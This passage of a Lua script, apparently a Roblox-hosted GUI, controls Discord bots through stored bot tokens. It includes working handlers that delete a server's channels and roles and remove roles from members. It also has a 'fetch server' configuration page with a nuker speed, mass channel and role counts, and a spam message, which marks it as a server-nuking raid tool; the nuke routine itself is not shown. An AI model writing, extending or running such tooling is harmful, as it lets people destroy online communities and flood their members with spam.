FetchServerCard.Name = "FetchServerCard"
FetchServerCard.Size = UDim2.new(1, -12, 1, -12)
FetchServerCard.Position = UDim2.new(0, 6, 0, 6)
FetchServerCard.BackgroundColor3 = Color3.fromRGB(58, 58, 64)
FetchServerCard.BorderSizePixel = 0
FetchServerCard.ClipsDescendants = true
FetchServerCard.ZIndex = 4
FetchServerCard.Parent = FetchServerPage
do
	local g = Instance.new("UIGradient")
	g.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(82, 82, 88)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(245, 245, 248)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(54, 54, 60))
	})
	g.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0, 0.12),
		NumberSequenceKeypoint.new(0.5, 0.78),
		NumberSequenceKeypoint.new(1, 0.14)
	})
	g.Rotation = 45
	g.Parent = FetchServerCard

	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = FetchServerCard

	applySpinningStroke(FetchServerCard, 2.2, false)
	applyBackgroundWithFallback(FetchServerCard, 4)
end

local FetchTitleLabel = Instance.new("TextLabel")
FetchTitleLabel.Size = UDim2.new(0.5, -16, 0, 26)
FetchTitleLabel.Position = UDim2.new(0, 12, 0, 8)
FetchTitleLabel.BackgroundTransparency = 1
FetchTitleLabel.Text = "جلب السيرفر"
FetchTitleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
FetchTitleLabel.TextSize = 18
FetchTitleLabel.Font = Enum.Font.GothamBold
FetchTitleLabel.TextXAlignment = Enum.TextXAlignment.Left
FetchTitleLabel.ZIndex = 5
FetchTitleLabel.Parent = FetchServerCard
applySpinningStroke(FetchTitleLabel, 1.3, true)

local FetchServerInfoLabel = Instance.new("TextLabel")
FetchServerInfoLabel.Size = UDim2.new(0.5, -16, 0, 22)
FetchServerInfoLabel.Position = UDim2.new(0, 12, 0, 36)
FetchServerInfoLabel.BackgroundTransparency = 1
FetchServerInfoLabel.Text = "اختر سيرفراً من قائمة تحديد السيرفر"
FetchServerInfoLabel.TextColor3 = Color3.fromRGB(242, 242, 246)
FetchServerInfoLabel.TextSize = 12
FetchServerInfoLabel.Font = Enum.Font.GothamBold
FetchServerInfoLabel.TextXAlignment = Enum.TextXAlignment.Left
FetchServerInfoLabel.TextTruncate = Enum.TextTruncate.AtEnd
FetchServerInfoLabel.ZIndex = 5
FetchServerInfoLabel.Parent = FetchServerCard
applySpinningStroke(FetchServerInfoLabel, 1.2, true)

local FetchActionBtn = Instance.new("TextButton")
FetchActionBtn.Name = "FetchActionBtn"
FetchActionBtn.Size = UDim2.new(0, 175, 0, 38)
FetchActionBtn.Position = UDim2.new(0, 12, 0, 64)
FetchActionBtn.Text = "جلب"
FetchActionBtn.ZIndex = 6
FetchActionBtn.Parent = FetchServerCard
do
	FetchActionBtn.BackgroundColor3 = Color3.fromRGB(76, 76, 84)
	FetchActionBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	FetchActionBtn.TextSize = 16
	FetchActionBtn.Font = Enum.Font.GothamBold
	FetchActionBtn.BorderSizePixel = 0
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = FetchActionBtn
	applySpinningStroke(FetchActionBtn, 1.8, false)
	applySpinningStroke(FetchActionBtn, 1.2, true)
	attachRightMouseEmoji(FetchActionBtn)
end

local FetchStatusLabel = Instance.new("TextLabel")
FetchStatusLabel.Size = UDim2.new(0.5, -16, 0, 56)
FetchStatusLabel.Position = UDim2.new(0, 12, 0, 110)
FetchStatusLabel.BackgroundTransparency = 1
FetchStatusLabel.Text = "السرعة: " .. tostring(NUKER_SPEED_NUM)
FetchStatusLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
FetchStatusLabel.TextSize = 12
FetchStatusLabel.TextWrapped = true
FetchStatusLabel.TextXAlignment = Enum.TextXAlignment.Left
FetchStatusLabel.Font = Enum.Font.GothamBold
FetchStatusLabel.ZIndex = 5
FetchStatusLabel.Parent = FetchServerCard
applySpinningStroke(FetchStatusLabel, 1.2, true)

local FetchConfigPanel = Instance.new("ScrollingFrame")
FetchConfigPanel.Name = "FetchConfigPanel"
FetchConfigPanel.Size = UDim2.new(0.5, -18, 1, -16)
FetchConfigPanel.Position = UDim2.new(0.5, 6, 0, 8)
FetchConfigPanel.BackgroundColor3 = Color3.fromRGB(48, 48, 54)
FetchConfigPanel.BorderSizePixel = 0
FetchConfigPanel.ScrollBarThickness = 3
FetchConfigPanel.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
FetchConfigPanel.CanvasSize = UDim2.new(0, 0, 0, 0)
FetchConfigPanel.AutomaticCanvasSize = Enum.AutomaticSize.Y
FetchConfigPanel.ZIndex = 5
FetchConfigPanel.Parent = FetchServerCard
applySpinningStroke(FetchConfigPanel, 1.6, false)
do
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = FetchConfigPanel
end

local FetchConfigLayout = Instance.new("UIListLayout")
FetchConfigLayout.Padding = UDim.new(0, 6)
FetchConfigLayout.SortOrder = Enum.SortOrder.LayoutOrder
FetchConfigLayout.Parent = FetchConfigPanel

local FetchSpeedBox = Instance.new("TextBox")
FetchSpeedBox.LayoutOrder = 1
FetchSpeedBox.Size = UDim2.new(1, -12, 0, 30)
FetchSpeedBox.Text = tostring(NUKER_SPEED_NUM)
FetchSpeedBox.ZIndex = 6
FetchSpeedBox.Parent = FetchConfigPanel
styleBox(FetchSpeedBox, "السرعة")

local FetchChNameBox = Instance.new("TextBox")
FetchChNameBox.LayoutOrder = 2
FetchChNameBox.Size = UDim2.new(1, -12, 0, 30)
FetchChNameBox.Text = customFetchChannelName
FetchChNameBox.ZIndex = 6
FetchChNameBox.Parent = FetchConfigPanel
styleBox(FetchChNameBox, "اسم الروم")

local FetchRoleNameBox = Instance.new("TextBox")
FetchRoleNameBox.LayoutOrder = 3
FetchRoleNameBox.Size = UDim2.new(1, -12, 0, 30)
FetchRoleNameBox.Text = customFetchRoleName
FetchRoleNameBox.ZIndex = 6
FetchConfigPanel.ChildAdded:Connect(function() end)
FetchRoleNameBox.Parent = FetchConfigPanel
styleBox(FetchRoleNameBox, "اسم الرول")

local FetchChCountBox = Instance.new("TextBox")
FetchChCountBox.LayoutOrder = 4
FetchChCountBox.Size = UDim2.new(1, -12, 0, 30)
FetchChCountBox.Text = tostring(customFetchChannelCount)
FetchChCountBox.ZIndex = 6
FetchChCountBox.Parent = FetchConfigPanel
styleBox(FetchChCountBox, "عدد الرومات")

local FetchRoleCountBox = Instance.new("TextBox")
FetchRoleCountBox.LayoutOrder = 5
FetchRoleCountBox.Size = UDim2.new(1, -12, 0, 30)
FetchRoleCountBox.Text = tostring(customFetchRoleCount)
FetchRoleCountBox.ZIndex = 6
FetchRoleCountBox.Parent = FetchConfigPanel
styleBox(FetchRoleCountBox, "عدد الرولات")

local FetchSpamMsgBox = Instance.new("TextBox")
FetchSpamMsgBox.LayoutOrder = 6
FetchSpamMsgBox.Size = UDim2.new(1, -12, 0, 44)
FetchSpamMsgBox.Text = customFetchSpamMessage
FetchSpamMsgBox.TextWrapped = true
FetchSpamMsgBox.ZIndex = 6
FetchSpamMsgBox.Parent = FetchConfigPanel
styleBox(FetchSpamMsgBox, "الرسالة")

local ApplyFetchConfigBtn = Instance.new("TextButton")
ApplyFetchConfigBtn.Name = "ApplyFetchConfigBtn"
ApplyFetchConfigBtn.LayoutOrder = 7
ApplyFetchConfigBtn.Size = UDim2.new(1, -12, 0, 32)
ApplyFetchConfigBtn.Text = "حفظ الإعدادات"
ApplyFetchConfigBtn.ZIndex = 6
ApplyFetchConfigBtn.Parent = FetchConfigPanel
styleButton(ApplyFetchConfigBtn, Color3.fromRGB(78, 78, 86), 12)
attachRightMouseEmoji(ApplyFetchConfigBtn)

local function syncFetchConfigValues()
	local parsedSpeed = tonumber(string.gsub(FetchSpeedBox.Text or "", "%s+", ""))
	if parsedSpeed and parsedSpeed > 0 then
		NUKER_SPEED_NUM = parsedSpeed
	end

	local chTrim = string.gsub(FetchChNameBox.Text or "", "^%s*(.-)%s*$", "%1")
	if chTrim ~= "" then
		customFetchChannelName = chTrim
	end

	local rlTrim = string.gsub(FetchRoleNameBox.Text or "", "^%s*(.-)%s*$", "%1")
	if rlTrim ~= "" then
		customFetchRoleName = rlTrim
	end

	local chNum = tonumber(string.gsub(FetchChCountBox.Text or "", "%s+", ""))
	if chNum and chNum > 0 then
		customFetchChannelCount = math.floor(chNum)
	end

	local rlNum = tonumber(string.gsub(FetchRoleCountBox.Text or "", "%s+", ""))
	if rlNum and rlNum > 0 then
		customFetchRoleCount = math.floor(rlNum)
	end

	if FetchSpamMsgBox.Text and FetchSpamMsgBox.Text ~= "" then
		customFetchSpamMessage = FetchSpamMsgBox.Text
	end

	FetchStatusLabel.Text = "السرعة: " .. tostring(NUKER_SPEED_NUM)
end

ApplyFetchConfigBtn.MouseButton1Click:Connect(function()
	syncFetchConfigValues()
	FetchStatusLabel.Text = "تم حفظ الإعدادات • السرعة: " .. tostring(NUKER_SPEED_NUM)
end)

FetchSpeedBox:GetPropertyChangedSignal("Text"):Connect(syncFetchConfigValues)
FetchChNameBox:GetPropertyChangedSignal("Text"):Connect(syncFetchConfigValues)
FetchRoleNameBox:GetPropertyChangedSignal("Text"):Connect(syncFetchConfigValues)
FetchChCountBox:GetPropertyChangedSignal("Text"):Connect(syncFetchConfigValues)
FetchRoleCountBox:GetPropertyChangedSignal("Text"):Connect(syncFetchConfigValues)
FetchSpamMsgBox:GetPropertyChangedSignal("Text"):Connect(syncFetchConfigValues)

local function clearList(container)
	for _, child in ipairs(container:GetChildren()) do
		if not child:IsA("UIListLayout") and not child:IsA("UICorner") and not child:IsA("UIStroke") and child.Name ~= "InterfaceBgImage" then
			child:Destroy()
		end
	end
end

local function hideAllTopPages()
	BotMainPage.Visible = false
	ServerSelectPage.Visible = false
	GuildControlPage.Visible = false
	PunishedPage.Visible = false
	FetchServerPage.Visible = false
	chatPolling = false
	chatToken = chatToken + 1
end

local function showBotMainPage()
	hideAllTopPages()
	BotMainPage.Visible = true
	CenterCard.Visible = true
	recordLastMenu("بوتك الرئيسي")
end

local function showPunishedPage()
	hideAllTopPages()
	PunishedPage.Visible = true
	recordLastMenu("المطردين والمحظورين")
end

local function updateFetchServerLabel()
	if selectedGuild then
		FetchServerInfoLabel.Text = tostring(selectedGuild.name or "Server") .. " (" .. tostring(selectedGuild.id or "") .. ")"
	else
		FetchServerInfoLabel.Text = "اختر سيرفراً من قائمة تحديد السيرفر"
	end
end

local function showFetchServerPage()
	if not isScriptOwner then return end
	hideAllTopPages()
	FetchServerPage.Visible = true
	updateFetchServerLabel()
	recordLastMenu("جلب السيرفر")
end

local function clearInfoRows()
	for _, child in ipairs(InfoHolder:GetChildren()) do
		if child:IsA("TextLabel") then
			child:Destroy()
		end
	end
end

local function addInfoRow(order, text)
	local row = Instance.new("TextLabel")
	row.LayoutOrder = order
	row.Size = UDim2.new(1, -4, 0, 17)
	row.BackgroundTransparency = 1
	row.Text = tostring(text)
	row.TextColor3 = Color3.fromRGB(255, 255, 255)
	row.TextSize = 11
	row.Font = Enum.Font.GothamSemibold
	row.TextXAlignment = Enum.TextXAlignment.Left
	row.TextTruncate = Enum.TextTruncate.AtEnd
	row.ZIndex = 6
	row.Parent = InfoHolder
	applySpinningStroke(row, 1.1, true)
end

local function populateBotData(botData, guildsData)
	clearInfoRows()
	if not botData then
		AvatarImage.Image = ""
		addInfoRow(1, "Status: Unavailable")
		return
	end

	local botId = tostring(botData.id or "")
	local avatarHash = botData.avatar
	local avatarUrl = ""
	if botId ~= "" and avatarHash and avatarHash ~= "" then
		local ext = string.sub(avatarHash, 1, 2) == "a_" and "gif" or "png"
		avatarUrl = "https://cdn.discordapp.com/avatars/" .. botId .. "/" .. avatarHash .. "." .. ext .. "?size=256"
		loadDiscordAsset(avatarUrl, function(asset)
			if AvatarImage and AvatarImage.Parent then
				AvatarImage.Image = asset
			end
		end)
	end

	local fullTag = tostring(botData.username or "")
	if botData.discriminator and botData.discriminator ~= "0" then
		fullTag = fullTag .. "#" .. tostring(botData.discriminator)
	end

	local guildCount = type(guildsData) == "table" and tostring(#guildsData) or "0"

	addInfoRow(1, "Username: " .. fullTag)
	addInfoRow(2, "Global Name: " .. tostring(botData.global_name or "None"))
	addInfoRow(3, "ID: " .. botId)
	addInfoRow(4, "Bot: " .. tostring(botData.bot))
	addInfoRow(5, "System: " .. tostring(botData.system))
	addInfoRow(6, "MFA Enabled: " .. tostring(botData.mfa_enabled))
	addInfoRow(7, "Verified: " .. tostring(botData.verified))
	addInfoRow(8, "Locale: " .. tostring(botData.locale or "None"))
	addInfoRow(9, "Flags: " .. tostring(botData.flags or 0))
	addInfoRow(10, "Public Flags: " .. tostring(botData.public_flags or 0))
	addInfoRow(11, "Premium Type: " .. tostring(botData.premium_type or 0))
	addInfoRow(12, "Servers: " .. guildCount)

	if isScriptOwner then
		showTopWelcomeBanner(
			"مرحباً بك يا " .. tostring(botData.username or "Bot"),
			"تم تسجيل الدخول بالبوت بنجاح (" .. botId .. ")",
			avatarUrl
		)
	end
end

local function refreshSavedBotsList()
	clearList(SavedBotsList)
	local bots = savedState.bots or {}
	for idx, b in ipairs(bots) do
		local item = Instance.new("Frame")
		item.LayoutOrder = idx
		item.Size = UDim2.new(1, -10, 0, 38)
		item.BackgroundColor3 = Color3.fromRGB(68, 68, 76)
		item.BorderSizePixel = 0
		item.ZIndex = 4
		item.Parent = SavedBotsList
		applySpinningStroke(item, 1.5, false)
		do
			local c = Instance.new("UICorner")
			c.CornerRadius = UDim.new(0, 12)
			c.Parent = item
		end

		local lbl = Instance.new("TextLabel")
		lbl.Size = UDim2.new(1, -110, 1, 0)
		lbl.Position = UDim2.new(0, 10, 0, 0)
		lbl.BackgroundTransparency = 1
		lbl.Text = tostring(b.username or "Bot") .. " (" .. tostring(b.id or "") .. ")"
		lbl.TextColor3 = Color3.fromRGB(255, 255, 255)
		lbl.TextSize = 12
		lbl.Font = Enum.Font.GothamBold
		lbl.TextXAlignment = Enum.TextXAlignment.Left
		lbl.TextTruncate = Enum.TextTruncate.AtEnd
		lbl.ZIndex = 5
		lbl.Parent = item
		applySpinningStroke(lbl, 1.1, true)

		local useBtn = Instance.new("TextButton")
		useBtn.Name = "UseBotBtn_" .. tostring(idx)
		useBtn.Size = UDim2.new(0, 64, 0, 26)
		useBtn.Position = UDim2.new(1, -94, 0.5, -13)
		useBtn.Text = "دخول"
		useBtn.ZIndex = 5
		useBtn.Parent = item
		styleButton(useBtn, Color3.fromRGB(84, 84, 92), 11)
		attachRightMouseEmoji(useBtn)

		useBtn.MouseButton1Click:Connect(function()
			TokenBox.Text = b.token
			LoginBtn:Activate()
		end)
	end
end

local function upsertSavedBot(token, botData)
	savedState.bots = savedState.bots or {}
	local found = false
	for _, entry in ipairs(savedState.bots) do
		if tostring(entry.id) == tostring(botData.id) then
			entry.token = token
			entry.username = botData.username
			found = true
			break
		end
	end
	if not found then
		table.insert(savedState.bots, 1, {
			id = tostring(botData.id),
			username = tostring(botData.username or "Bot"),
			token = token
		})
	end
	savedState.token = token
	savedState.autoLoggedIn = true
	saveState()
	refreshSavedBotsList()
end

local function hideAllGuildSubTabs()
	EditServerTab.Visible = false
	ChannelsViewTab.Visible = false
	EditChannelsTab.Visible = false
	RolesViewTab.Visible = false
	EditRolesTab.Visible = false
	MembersTab.Visible = false
	chatPolling = false
	chatToken = chatToken + 1
end

local selectedRoleForView = nil
local selectedRoleForRemove = nil
local selectedMemberForProfile = nil

local function renderRoleMembers(roleObj, targetScroll, allowRemove)
	clearList(targetScroll)
	if not roleObj then return end
	local roleId = tostring(roleObj.id)
	for idx, m in ipairs(currentMembers) do
		local rolesArr = m.roles or {}
		local hasRole = false
		for _, rId in ipairs(rolesArr) do
			if tostring(rId) == roleId then
				hasRole = true
				break
			end
		end
		if hasRole and m.user then
			local row = Instance.new("Frame")
			row.LayoutOrder = idx
			row.Size = UDim2.new(1, -6, 0, 36)
			row.BackgroundColor3 = Color3.fromRGB(70, 70, 78)
			row.BorderSizePixel = 0
			row.ZIndex = 8
			row.Parent = targetScroll
			applySpinningStroke(row, 1.5, false)
			do
				local c = Instance.new("UICorner")
				c.CornerRadius = UDim.new(0, 12)
				c.Parent = row
			end

			local av = Instance.new("ImageLabel")
			av.Size = UDim2.new(0, 26, 0, 26)
			av.Position = UDim2.new(0, 5, 0.5, -13)
			av.BackgroundColor3 = Color3.fromRGB(52, 52, 58)
			av.BorderSizePixel = 0
			av.ZIndex = 9
			av.Parent = row
			applySpinningStroke(av, 1.4, false)
			do
				local c = Instance.new("UICorner")
				c.CornerRadius = UDim.new(1, 0)
				c.Parent = av
			end
			if m.user.avatar and m.user.avatar ~= "" then
				local ext = string.sub(m.user.avatar, 1, 2) == "a_" and "gif" or "png"
				loadDiscordAsset("https://cdn.discordapp.com/avatars/" .. tostring(m.user.id) .. "/" .. m.user.avatar .. "." .. ext .. "?size=128", function(asset)
					if av and av.Parent then av.Image = asset end
				end)
			end

			local nm = Instance.new("TextLabel")
			nm.Size = UDim2.new(1, allowRemove and -108 or -38, 1, 0)
			nm.Position = UDim2.new(0, 35, 0, 0)
			nm.BackgroundTransparency = 1
			nm.Text = tostring(m.nick or m.user.global_name or m.user.username)
			nm.TextColor3 = Color3.fromRGB(255, 255, 255)
			nm.TextSize = 11
			nm.Font = Enum.Font.GothamBold
			nm.TextXAlignment = Enum.TextXAlignment.Left
			nm.TextTruncate = Enum.TextTruncate.AtEnd
			nm.ZIndex = 9
			nm.Parent = row
			applySpinningStroke(nm, 1.1, true)

			if allowRemove then
				local remBtn = Instance.new("TextButton")
				remBtn.Name = "RemoveRoleMemberBtn_" .. tostring(idx)
				remBtn.Size = UDim2.new(0, 42, 0, 24)
				remBtn.Position = UDim2.new(1, -72, 0.5, -12)
				remBtn.Text = "إزالة"
				remBtn.ZIndex = 9
				remBtn.Parent = row
				styleButton(remBtn, Color3.fromRGB(84, 84, 92), 10)
				attachRightMouseEmoji(remBtn)

				remBtn.MouseButton1Click:Connect(function()
					if not selectedGuild or not activeToken then return end
					task.spawn(function()
						local headers = { ["Authorization"] = "Bot " .. activeToken }
						local code = httpJson("DELETE", "https://discord.com/api/v10/guilds/" .. tostring(selectedGuild.id) .. "/members/" .. tostring(m.user.id) .. "/roles/" .. roleId, headers, nil)
						if code and code >= 200 and code < 300 then
							for i, rId in ipairs(m.roles) do
								if tostring(rId) == roleId then
									table.remove(m.roles, i)
									break
								end
							end
							renderRoleMembers(roleObj, targetScroll, true)
						end
					end)
				end)
			end
		end
	end
end

local function countRoleMembers(roleId)
	local count = 0
	for _, m in ipairs(currentMembers) do
		for _, rId in ipairs(m.roles or {}) do
			if tostring(rId) == tostring(roleId) then
				count = count + 1
				break
			end
		end
	end
	return count
end

local function refreshRolesLists()
	clearList(RolesListScroll)
	clearList(EditRolesListScroll)
	for idx, r in ipairs(currentRoles) do
		if tostring(r.name) ~= "@everyone" then
			local count = countRoleMembers(r.id)

			local item = Instance.new("Frame")
			item.LayoutOrder = idx
			item.Size = UDim2.new(1, -8, 0, 42)
			item.BackgroundColor3 = Color3.fromRGB(68, 68, 76)
			item.BorderSizePixel = 0
			item.ZIndex = 7
			item.Parent = RolesListScroll
			applySpinningStroke(item, 1.5, false)
			do
				local c = Instance.new("UICorner")
				c.CornerRadius = UDim.new(0, 12)
				c.Parent = item
			end

			local lbl = Instance.new("TextLabel")
			lbl.Size = UDim2.new(1, -108, 1, 0)
			lbl.Position = UDim2.new(0, 8, 0, 0)
			lbl.BackgroundTransparency = 1
			lbl.Text = tostring(r.name) .. " (" .. tostring(count) .. ")"
			lbl.TextColor3 = Color3.fromRGB(255, 255, 255)
			lbl.TextSize = 11
			lbl.Font = Enum.Font.GothamBold
			lbl.TextXAlignment = Enum.TextXAlignment.Left
			lbl.TextTruncate = Enum.TextTruncate.AtEnd
			lbl.ZIndex = 8
			lbl.Parent = item
			applySpinningStroke(lbl, 1.1, true)

			local membersBtn = Instance.new("TextButton")
			membersBtn.Name = "RoleMembersBtn_" .. tostring(idx)
			membersBtn.Size = UDim2.new(0, 62, 0, 26)
			membersBtn.Position = UDim2.new(1, -96, 0.5, -13)
			membersBtn.Text = "الأعضاء"
			membersBtn.ZIndex = 8
			membersBtn.Parent = item
			styleButton(membersBtn, Color3.fromRGB(84, 84, 92), 11)
			attachRightMouseEmoji(membersBtn)

			membersBtn.MouseButton1Click:Connect(function()
				selectedRoleForView = r
				RoleMembersTitle.Text = "أعضاء الرول: " .. tostring(r.name) .. " (" .. tostring(count) .. ")"
				renderRoleMembers(r, RoleMembersScroll, false)
			end)

			local editItem = Instance.new("Frame")
			editItem.LayoutOrder = idx
			editItem.Size = UDim2.new(1, -8, 0, 38)
			editItem.BackgroundColor3 = Color3.fromRGB(68, 68, 76)
			editItem.BorderSizePixel = 0
			editItem.ZIndex = 7
			editItem.Parent = EditRolesListScroll
			applySpinningStroke(editItem, 1.5, false)
			do
				local c = Instance.new("UICorner")
				c.CornerRadius = UDim.new(0, 12)
				c.Parent = editItem
			end

			local eLbl = Instance.new("TextLabel")
			eLbl.Size = UDim2.new(1, -124, 1, 0)
			eLbl.Position = UDim2.new(0, 6, 0, 0)
			eLbl.BackgroundTransparency = 1
			eLbl.Text = tostring(r.name)
			eLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
			eLbl.TextSize = 11
			eLbl.Font = Enum.Font.GothamBold
			eLbl.TextXAlignment = Enum.TextXAlignment.Left
			eLbl.TextTruncate = Enum.TextTruncate.AtEnd
			eLbl.ZIndex = 8
			eLbl.Parent = editItem
			applySpinningStroke(eLbl, 1.1, true)

			local pickBtn = Instance.new("TextButton")
			pickBtn.Name = "PickRoleMembersBtn_" .. tostring(idx)
			pickBtn.Size = UDim2.new(0, 38, 0, 24)
			pickBtn.Position = UDim2.new(1, -118, 0.5, -12)
			pickBtn.Text = "أعضاء"
			pickBtn.ZIndex = 8
			pickBtn.Parent = editItem
			styleButton(pickBtn, Color3.fromRGB(78, 78, 86), 10)
			attachRightMouseEmoji(pickBtn)

			local delBtn = Instance.new("TextButton")
			delBtn.Name = "DeleteRoleBtn_" .. tostring(idx)
			delBtn.Size = UDim2.new(0, 36, 0, 24)
			delBtn.Position = UDim2.new(1, -64, 0.5, -12)
			delBtn.Text = "حذف"
			delBtn.ZIndex = 8
			delBtn.Parent = editItem
			styleButton(delBtn, Color3.fromRGB(84, 84, 92), 10)
			attachRightMouseEmoji(delBtn)

			pickBtn.MouseButton1Click:Connect(function()
				selectedRoleForRemove = r
				RoleRemoveTitle.Text = "إزالة من: " .. tostring(r.name)
				renderRoleMembers(r, RoleRemoveScroll, true)
			end)

			delBtn.MouseButton1Click:Connect(function()
				if not selectedGuild or not activeToken then return end
				task.spawn(function()
					local headers = { ["Authorization"] = "Bot " .. activeToken }
					local code = httpJson("DELETE", "https://discord.com/api/v10/guilds/" .. tostring(selectedGuild.id) .. "/roles/" .. tostring(r.id), headers, nil)
					if code and code >= 200 and code < 300 then
						EditRoleStatus.Text = "تم حذف الرول"
						for i, itemR in ipairs(currentRoles) do
							if tostring(itemR.id) == tostring(r.id) then
								table.remove(currentRoles, i)
								break
							end
						end
						refreshRolesLists()
					else
						EditRoleStatus.Text = "فشل حذف الرول"
					end
				end)
			end)
		end
	end
end

local function refreshManageChannelsList()
	clearList(ManageChListScroll)
	for idx, ch in ipairs(currentChannels) do
		local row = Instance.new("Frame")
		row.LayoutOrder = idx
		row.Size = UDim2.new(1, -8, 0, 62)
		row.BackgroundColor3 = Color3.fromRGB(68, 68, 76)
		row.BorderSizePixel = 0
		row.ZIndex = 7
		row.Parent = ManageChListScroll
		applySpinningStroke(row, 1.5, false)
		do
			local c = Instance.new("UICorner")
			c.CornerRadius = UDim.new(0, 12)
			c.Parent = row
		end

		local renameBox = Instance.new("TextBox")
		renameBox.Size = UDim2.new(1, -138, 0, 24)
		renameBox.Position = UDim2.new(0, 6, 0, 5)
		renameBox.Text = tostring(ch.name or "")
		renameBox.ZIndex = 8
		renameBox.Parent = row
		styleBox(renameBox, "اسم الروم")

		local saveBtn = Instance.new("TextButton")
		saveBtn.Name = "SaveChNameBtn_" .. tostring(idx)
		saveBtn.Size = UDim2.new(0, 42, 0, 24)
		saveBtn.Position = UDim2.new(1, -128, 0, 5)
		saveBtn.Text = "تغيير"
		saveBtn.ZIndex = 8
		saveBtn.Parent = row
		styleButton(saveBtn, Color3.fromRGB(78, 78, 86), 10)
		attachRightMouseEmoji(saveBtn)

		local delBtn = Instance.new("TextButton")
		delBtn.Name = "DeleteChBtn_" .. tostring(idx)
		delBtn.Size = UDim2.new(0, 40, 0, 24)
		delBtn.Position = UDim2.new(1, -68, 0, 5)
		delBtn.Text = "حذف"
		delBtn.ZIndex = 8
		delBtn.Parent = row
		styleButton(delBtn, Color3.fromRGB(84, 84, 92), 10)
		attachRightMouseEmoji(delBtn)

		local infoLbl = Instance.new("TextLabel")
		infoLbl.Size = UDim2.new(1, -12, 0, 20)
		infoLbl.Position = UDim2.new(0, 6, 0, 34)
		infoLbl.BackgroundTransparency = 1
		infoLbl.Text = "ID: " .. tostring(ch.id) .. " | Type: " .. tostring(ch.type)
		infoLbl.TextColor3 = Color3.fromRGB(242, 242, 246)
		infoLbl.TextSize = 10
		infoLbl.Font = Enum.Font.GothamMedium
		infoLbl.TextXAlignment = Enum.TextXAlignment.Left
		infoLbl.ZIndex = 8
		infoLbl.Parent = row
		applySpinningStroke(infoLbl, 1.1, true)

		saveBtn.MouseButton1Click:Connect(function()
			if not selectedGuild or not activeToken then return end
			local newName = string.gsub(renameBox.Text, "^%s*(.-)%s*$", "%1")
			if newName == "" then return end
			task.spawn(function()
				local headers = {
					["Authorization"] = "Bot " .. activeToken,
					["Content-Type"] = "application/json"
				}
				local code = httpJson("PATCH", "https://discord.com/api/v10/channels/" .. tostring(ch.id), headers, { name = newName })
				if code and code >= 200 and code < 300 then
					ch.name = newName
					EditChStatus.Text = "تم تغيير اسم الروم"
				else
					EditChStatus.Text = "فشل تغيير الاسم"
				end
			end)
		end)

		delBtn.MouseButton1Click:Connect(function()
			if not selectedGuild or not activeToken then return end
			task.spawn(function()
				local headers = { ["Authorization"] = "Bot " .. activeToken }
				local code = httpJson("DELETE", "https://discord.com/api/v10/channels/" .. tostring(ch.id), headers, nil)
				if code and code >= 200 and code < 300 then
					EditChStatus.Text = "تم حذف الروم"
					for i, itemC in ipairs(currentChannels) do
						if tostring(itemC.id) == tostring(ch.id) then
							table.remove(currentChannels, i)
							break
						end
					end
					refreshManageChannelsList()
				else
					EditChStatus.Text = "فشل حذف الروم"
				end
			end)
		end)
	end
end

local function appendDiscordMessageRow(msg)
	if not msg or not msg.author then return end
	local row = Instance.new("Frame")
	row.Name = "Msg_" .. tostring(msg.id)
	row.Size = UDim2.new(1, -8, 0, 48)
	row.BackgroundColor3 = Color3.fromRGB(64, 64, 72)
	row.BorderSizePixel = 0
	row.ZIndex = 8
	row.Parent = ChatMessagesScroll
	applySpinningStroke(row, 1.5, false)
	do
		local c = Instance.new("UICorner")
		c.CornerRadius = UDim.new(0, 12)
		c.Parent = row
	end

	local av = Instance.new("ImageLabel")
	av.Size = UDim2.new(0, 34, 0, 34)
	av.Position = UDim2.new(0, 6, 0, 7)
	av.BackgroundColor3 = Color3.fromRGB(52, 52, 58)
	av.BorderSizePixel = 0
	av.ZIndex = 9
	av.Parent = row
	applySpinningStroke(av, 1.4, false)
	do
		local c = Instance.new("UICorner")
		c.CornerRadius = UDim.new(1, 0)
		c.Parent = av
	end
	if msg.author.avatar and msg.author.avatar ~= "" then
		local ext = string.sub(msg.author.avatar, 1, 2) == "a_" and "gif" or "png"
		loadDiscordAsset("https://cdn.discordapp.com/avatars/" .. tostring(msg.author.id) .. "/" .. msg.author.avatar .. "." .. ext .. "?size=128", function(asset)
			if av and av.Parent then av.Image = asset end
		end)
	end

	local authorLbl = Instance.new("TextLabel")
	authorLbl.Size = UDim2.new(1, -48, 0, 16)
	authorLbl.Position = UDim2.new(0, 46, 0, 5)
	authorLbl.BackgroundTransparency = 1
	authorLbl.Text = tostring(msg.author.global_name or msg.author.username)
	authorLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
	authorLbl.TextSize = 12
	authorLbl.Font = Enum.Font.GothamBold
	authorLbl.TextXAlignment = Enum.TextXAlignment.Left
	authorLbl.TextTruncate = Enum.TextTruncate.AtEnd
	authorLbl.ZIndex = 9
	authorLbl.Parent = row
	applySpinningStroke(authorLbl, 1.1, true)

	local contentText = tostring(msg.content or "")
	if contentText == "" and msg.attachments and #msg.attachments > 0 then
		contentText = tostring(msg.attachments[1].url or "[Attachment]")
	end

	local bodyLbl = Instance.new("TextLabel")
	bodyLbl.Size = UDim2.new(1, -48, 0, 22)
	bodyLbl.Position = UDim2.new(0, 46, 0, 22)
	bodyLbl.BackgroundTransparency = 1
	bodyLbl.Text = contentText
	bodyLbl.TextColor3 = Color3.fromRGB(242, 242, 246)
	bodyLbl.TextSize = 11
	bodyLbl.TextWrapped = true
	bodyLbl.Font = Enum.Font.GothamMedium
	bodyLbl.TextXAlignment = Enum.TextXAlignment.Left
	bodyLbl.ZIndex = 9
	bodyLbl.Parent = row
	applySpinningStroke(bodyLbl, 1.1, true)
end

local function openChannelChat(ch)
	selectedChannelId = tostring(ch.id)
	lastMessageId = nil
	ChatHeader.Text = "# " .. tostring(ch.name)
	clearList(ChatMessagesScroll)
	chatPolling = true
	chatToken = chatToken + 1
	local myToken = chatToken

	task.spawn(function()
